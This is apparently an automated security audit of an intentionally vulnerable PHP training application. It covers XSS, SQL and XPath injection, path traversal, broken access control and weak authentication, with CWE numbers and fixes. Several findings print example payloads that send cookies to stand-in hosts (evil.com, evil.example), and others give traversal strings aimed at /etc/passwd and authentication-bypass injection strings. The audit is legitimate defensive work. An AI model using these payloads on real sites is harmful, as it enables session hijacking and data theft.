
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/AccessControlMatrix/index.php:73-74`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: Both `$_POST['user']` (line 73) and `$resource` taken directly from `$_POST['resource']` (line 69) are interpolated into an HTML string that is appended to `$this->htmlContent` (line 87) and rendered to the victim's browser without any output encoding (`htmlspecialchars`/`htmlentities`) or input validation. An attacker can craft a request to this lesson endpoint with e.g. `user=<script>document.location='https://evil.example/?c='+document.cookie</script>` or `resource=<img src=x onerror=...>`, and the payload executes in the browser of anyone who views the response (or is tricked into submitting the crafted form). Impact: session hijacking, cookie theft, defacement, or phishing within the application's origin.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on privileged "Delete" action (broken access control)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The "Delete" button is only rendered in the UI for users with the `admin` role, but the server-side handler never verifies the caller's role before executing `deleteUser()`. Any authenticated user (e.g., an `employee` or `manager`) can submit a forged POST request with `action=Delete` and an arbitrary `user` id to delete any account in the system. The role lookup result is only used to mark the lesson complete, not to enforce authorization. This is the classic business-layer access control bypass: the client-side UI is treated as the security boundary.

### [MEDIUM] Insecure Direct Object Reference on "View" action exposes sensitive PII of any user
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89` (and `205`)
- **CWE**: CWE-639
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
```
```
$userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: The `View` action passes the attacker-supplied `$_POST['user']` id directly to `getUsers()` without checking that the id belongs to the currently logged-in user. The rendered page discloses salary, street, city, phone, credit card number, and credit limit. While the UI restricts employees to viewing only their own record, any authenticated user can tamper the POST body with another user's id and retrieve that user's full PII/financial details (horizontal privilege escalation).

### [LOW] Plaintext password storage and hardcoded credentials
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:300-322`
- **CWE**: CWE-256
- **Evidence**:
```
"(role, first_name, last_name, password, street, city, phone, salary, cc_no, cc_limit) values
('employee', 'Larry', 'Stooge', 'larry', '9175 Guilford Rd',
...
('admin', 'John', 'Wayne', 'john', '129 Third St',
'New York, NY', '610-213-1134', '200000', '4437334565679921', '30000')"
```
- **Explanation**: Passwords are stored in the database in plaintext (compared verbatim in `validateLogin()` at line 265) and the credentials are hardcoded in the source. Anyone with read access to the database or source code obtains valid login credentials for all accounts, including the `admin` account. Additionally, sensitive data such as full credit card numbers are stored unmasked and in plaintext, amplifying the impact of the IDOR above.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288 (Authentication Bypass Using Alternate Path) / CWE-755 (Improper Handling of Exceptional Conditions)
- **Evidence**:
```
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: The authentication logic relies on a `try/catch` block. If the credential check at line 79 throws an exception (e.g., because `$_POST['password']` is not set, or a parameter is manipulated so the comparison fails abnormally), the `catch` block runs *instead of* the failure path. The critical consequence is that `deleteSessionData(self::SESSION_NAME)` at line 84 is never executed, so the session value saved at line 76 (`$this->saveSessionData(self::SESSION_NAME, $_POST['username'])`) survives. The code at line 99 (`if ($user = $this->getSessionData(self::SESSION_NAME))`) then treats the user as logged in and displays the authenticated welcome message — without ever validating credentials. An attacker simply submits a valid `username` (or any username) while omitting the `password` parameter or otherwise forcing an exception in the comparison, achieving authentication bypass. This is a textbook fail-open design: errors during authentication must default to denying access, not granting it.

### [MEDIUM] Reflected/stored XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:121`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
        $this->htmlContent .= "<h4>Welcome $username.</h4><br>
```
- **Explanation**: The `$username` value originates directly from user input at line 76 (`$_POST['username']`), is persisted in the session, and is later interpolated into the HTML response at line 121 without any output encoding (`htmlspecialchars`/`htmlentities`). An attacker submits a username such as `<script>document.location='//evil.com/?c='+document.cookie</script>`; if the fail-open path (or any path that keeps the session) leaves them "logged in", the payload is rendered in the page on subsequent requests. Since the payload is persisted in session data, it executes repeatedly for that session and can be used to hijack the victim's session cookies or perform actions on their behalf.

### [LOW] Hardcoded plaintext credentials
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
    const USERNAME = "webgoat";
    const PASSWORD = "webgoat";
```
- **Explanation**: Valid credentials are hardcoded in source in plaintext and compared with a direct string equality check (line 79). Anyone with access to the source (or the deployed code) learns the credentials, and there is no hashing or credential store. In a real application this would allow trivial authentication bypass by anyone who can read the code repository or binary.

## challenges/single/ForcedBrowsing/index.php

### [HIGH] Missing authorization on sensitive configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-425 (Direct Request / Forced Browsing); also CWE-862 (Missing Authorization)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
```php
private function showConfig()
{
    $this->removeHTMLContent();
    $this->htmlContent .= "<h4>Welcome to the configuration page. You can reset the admin password</h4>";
}
```
- **Explanation**: The application exposes an administrative configuration page based solely on the request URL (`__r` ending in `/conf`). There is no authentication or authorization check of any kind before serving the page — no session validation, no role check, no capability token. Any unauthenticated attacker can directly request the guessable URL (e.g., `/.../conf`) and reach the admin configuration page, which advertises the ability to reset the admin password. This is a classic forced-browsing / broken access control flaw: security of the sensitive resource depends on the URL being secret ("security by obscurity") rather than on an enforced server-side access check. An attacker who guesses or enumerates the URL gains unauthorized access to administrative functionality, leading to full account takeover via the admin password reset.

## challenges/single/ForgotPassword/index.php

### [HIGH] Reflected XSS via unescaped user input in HTML output
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: The `username` POST parameter is interpolated directly into the HTML response without any output encoding (`htmlspecialchars`). An attacker can craft an auto-submitting form or a cross-site request that submits `username` containing `<script>...</script>` or an `<img onerror=...>` payload; when a victim triggers the request (the value must only pass the `$_POST['submit']` check, not the correct-username comparison, since the error path also renders the page — though the payload echoes only on the success branch, an attacker who knows the answer "admin"/"green" can force the payload through), the injected JavaScript executes in the victim's session, enabling session hijacking or actions on behalf of the user.

### [MEDIUM] No brute-force protection on password recovery (no lockout/rate limiting)
- **File**: `challenges/single/ForgotPassword/index.php:71-86`
- **CWE**: CWE-307
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
```
- **Explanation**: The password-recovery mechanism accepts unlimited guesses of the secret question ("favorite color") with no rate limiting, account lockout, or CAPTCHA. Since the answer space is tiny (a common color from a small dictionary), an attacker can brute-force the answer for any known username (e.g., `admin`) and obtain the account's plaintext password, fully compromising the account.

### [LOW] Hardcoded plaintext credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The username and plaintext password are hardcoded in the source. Anyone with access to the repository or the deployed source (including via any source-disclosure bug elsewhere in the application) obtains valid admin credentials. Additionally, the recovery flow returns the password in plaintext (line 81), meaning passwords are stored reversibly rather than hashed, which violates CWE-916/256. In a real deployment this would be a HIGH issue; it is rated LOW here because the file is an intentionally vulnerable training lesson.

## challenges/single/HTTPOnly/index.php

### [LOW] Session-like cookie set without HttpOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u`, which mimics a session identifier (`SESSION-123456678`), is set with the `$httponly` parameter explicitly set to `false`. Without the HttpOnly flag, the cookie is readable by client-side JavaScript, so any XSS vulnerability in the application (or an injected script) can exfiltrate the cookie value via `document.cookie`, enabling session hijacking. While this is intentional for the lesson's demonstration purpose, in a production context this would be an insecure cookie configuration; the flag should default to `true` (as done on line 76) and only be relaxed deliberately.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side price trusted in server-side calculation (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65-68`
- **CWE**: CWE-602
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The server computes the amount charged using the `price` value submitted by the client (transmitted via a hidden HTML form field, per the lesson hints). An attacker can intercept the request with a proxy (e.g., Burp/ZAP) or craft a POST request directly and set `price` to an arbitrary value (e.g., `1`), causing the application to charge an attacker-controlled amount. In a real e-commerce application this flaw allows purchasing items at manipulated prices or bypassing payment checks entirely, since the server never validates the price against a trusted server-side catalog.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unescaped user input
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The user-supplied `username` parameter is decoded and then concatenated directly into the HTML response without any output encoding (`htmlspecialchars`/`htmlentities`). An attacker can submit a payload such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` as `username` (via POST, e.g., through a crafted auto-submitting form or by luring a victim to a page that posts to this endpoint). The injected script executes in the victim's browser in the context of the application, enabling session/cookie theft, defacement, or drive-by attacks against other users (e.g., an admin reviewing the lesson). Note that even the "sanitization" present only replaces `\n` with `<br>`, which itself injects HTML and does not neutralize any script content. Additionally, the extra `urldecode()` on line 67 double-decodes the input, allowing WAF/filter bypasses via percent-encoded payloads (e.g., `%253Cscript%253E`).

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `station` parameter from `$_POST['station']` (line 106) is passed unvalidated and unescaped into `getWeatherInfo()`, where it is concatenated directly into the SQL query. An attacker can submit e.g. `101 OR 1=1` (or worse, stacked/UNION payloads depending on the `\jf::SQL` wrapper) to manipulate the query, dump arbitrary data from the `weather_info` table or other tables accessible to the DB user, and bypass the intended query logic. The lesson's own hints confirm the injection point is reachable via a forged POST request. The fix is to use a parameterized query (placeholder binding) instead of string concatenation.

### [MEDIUM] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw value of `$_POST['station']` is interpolated directly into the HTML response without any output encoding. An attacker can craft a POST request (or a link/form that auto-submits it) with `station` containing e.g. `"><script>document.location='//evil.com/?c='+document.cookie</script>`, which will execute in the browser of any user who views the result — enabling session hijacking, credential theft, or defacement. The query results echoed at lines 109–116 are also rendered unescaped, providing an additional stored/reflected injection sink if the underlying data is attacker-influenced. Use `htmlspecialchars()` on all dynamic output.

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal — Arbitrary File Read via unsanitized `$_POST['file']`
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the allowed directory path and passed to `file_get_contents()` with no canonicalization or validation. An attacker can POST `file=../../../../etc/passwd` (or any absolute path such as `file=/etc/shadow`, since concatenating an absolute path onto a base path makes PHP resolve the absolute path) to read arbitrary files readable by the web server user, including configuration files, credentials, and source code. The lesson's own completion check (`strpos($fileName, "/") != false`) confirms traversal is possible rather than preventing it; it only gates a flag and does not restrict file access.

### [MEDIUM] Reflected XSS via unsanitized `$_POST['file']` echoed into HTML
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: The attacker-controlled `file` parameter is echoed back into the HTML response without `htmlspecialchars()` or any output encoding. A request such as `file=<img src=x onerror=alert(document.cookie)>` (which also passes the `file_exists` check only if a matching file exists, but the payload still renders in the error-free branch; alternatively any value reflected in the page context) executes attacker-supplied JavaScript in the victim's browser, enabling session cookie theft, defacement, or driving authenticated actions. The same unescaped value is also inserted into `<option value='$file'>` at line 77, though that value comes from the directory listing rather than user input.

## challenges/single/SessionFixation/index.php

### [MEDIUM] Stored XSS via unescaped email content rendered into page
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['stage1'])) {  // Stage 1 submission
    $validLink = "?SID=";
    if (strpos($_POST['content'], $validLink)) {
        ...
        $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
```
```php
private function showStage2($emailContent)
{
    $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
    $this->htmlContent .= $emailContent;
}
```
- **Explanation**: User-supplied `$_POST['content']` is stored verbatim in the session and later concatenated directly into `$this->htmlContent` without any HTML encoding. The only validation is `strpos($_POST['content'], "?SID=")`, which an attacker trivially satisfies by embedding `?SID=` inside the payload (e.g. `<img src=x onerror=alert(1)>?SID=x`). The injected markup is then rendered in the page when stage 2 is displayed, executing attacker-controlled JavaScript in the victim's browser. Because the payload is persisted in the session, it re-executes on every subsequent stage-2 render. Impact: session/cookie theft and arbitrary client-side actions within the application. The content should be escaped with `htmlspecialchars()` before output.

### [LOW] Hardcoded credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Valid login credentials are hardcoded as plaintext constants and are also disclosed in the hint text at line 67 (`'Stage 3: Log in as Jane with user name jane and password tarzan'`). Anyone with access to the source (or the rendered hints page) obtains working credentials for the lesson's login form. Credentials should not be embedded in source or revealed in UI hints; if a fixed demo account is required, it should be clearly flagged as a non-production test account and stored outside the codebase.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Predictable, trivially reversible authentication cookie allows session forgery
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131-138`
- **CWE**: CWE-347
- **Evidence**:
```
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: The "authentication cookie" is not cryptographically protected — it is merely the username concatenated with a hardcoded constant salt (`"12345"`), then obfuscated by incrementing each character's ASCII value by one and reversing the string. This transformation is trivially reversible by anyone, and the cookie value is fully forgeable offline: an attacker who knows (or guesses) a valid username, such as `alice`, can compute `encode("alice" . "12345")` themselves and set the `AuthCookie` cookie to that value. The server then treats the request as authenticated (lines 89–100), granting access without knowing any password. This is a complete authentication bypass via cookie forgery, not just a theoretical weakness.

### [HIGH] Hardcoded credentials
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32-34, 71, 74`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
...
        if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
...
        } elseif ($_POST['username'] == self::USERNAME2 && $_POST['password'] == self::USERNAME2) {
```
- **Explanation**: Valid usernames and passwords are hardcoded in source, and each account's password is identical to its username (`webgoat`/`webgoat`, `owasp`/`owasp`). Anyone with access to the source (or who performs trivially guessable credential attempts) can log in as any user. Passwords are also never hashed — they are stored and compared as plaintext strings, compounding the weakness (CWE-256).

### [LOW] Session cookie set without HttpOnly/Secure attributes
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The authentication cookie is issued without the `HttpOnly` or `Secure` flags, so it is readable by JavaScript (enabling theft via any XSS) and transmittable over plaintext HTTP, allowing interception by a network attacker.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection via unsanitized POST parameters
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are interpolated directly into the XPath query string with no escaping or validation. An attacker can break out of the quoted predicate — e.g. submitting `username = ' or '1'='1` (with an arbitrary password) or `username = ' or contains(loginID,'a') or '` — to alter the query's boolean logic, bypass authentication, and dump every employee record (login IDs, account numbers, salaries) from `employees.xml`. In this code, returning more than one match (`count($employees) > 1`) marks the lesson as completed, demonstrating the authentication bypass; in a real application the same flaw would allow full authentication bypass and data exfiltration from the XML datastore. There is no input sanitization, parameterized XPath (e.g. `xpath()` with bound variables via `XSLT`/`DOMXPath::evaluate` with quoting), or output encoding anywhere in the request path.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS1/index.php:71-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is interpolated directly into an HTML string without any output encoding (`htmlspecialchars`/`htmlentities`) or input sanitization, and the resulting string is appended to the page content rendered to the victim's browser. An attacker can submit a `pin` value such as `<script>document.location='http://evil.com/?c='+document.cookie</script>` or an `<img src=x onerror=...>` payload; the validation branch (`!is_numeric($pin)`) is the one that reflects the value, so any non-numeric input is echoed back verbatim. Since the payload is rendered in the context of the application's origin, an attacker can steal session cookies (the lesson hints even reference disclosing the JSESSIONID cookie), hijack sessions, deface content, or perform actions on behalf of the victim. The fix is to encode `$pin` with `htmlspecialchars($pin, ENT_QUOTES, 'UTF-8')` before embedding it in HTML.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: User-supplied input from `$_POST['message']` (line 65) is stored in the database via `addMessage()` without any sanitization, and is later rendered directly into the HTML page without HTML-encoding. An attacker can submit a message such as `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is persisted and then executed in the browser of every user who views the lesson page. Because the payload is stored server-side, it delivers a persistent XSS attack against all visitors, enabling session hijacking, credential theft, or defacement. The fix is to escape output with `htmlspecialchars($message['message'], ENT_QUOTES, 'UTF-8')` before embedding it in HTML.

## challenges/single/XSS3/index.php

### [MEDIUM] Reflected XSS via unsanitized `$_POST['message']`
- **File**: `challenges/single/XSS3/index.php:61-63`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: User-controlled input from `$_POST['message']` is passed directly to `addMessage()` without any sanitization or output encoding. In this codebase, `addMessage()` stores the message and it is later rendered into the lesson's HTML response, so an attacker can submit a payload such as `<script>document.location='https://evil.example/?c='+document.cookie</script>` (or an `<img onerror=...>` variant) via the `message` POST parameter to achieve script execution in the browser of any user who views the lesson page (session/cookie theft, defacement, actions on behalf of the victim).

Note: this is an intentionally vulnerable training exercise (the lesson's purpose is DOM XSS, with the client-side sink in `content.html`), but the server-side injection point shown here is a real, exploitable XSS sink in the code as written. If this pattern were reused outside the sandboxed challenge context, severity would be HIGH.
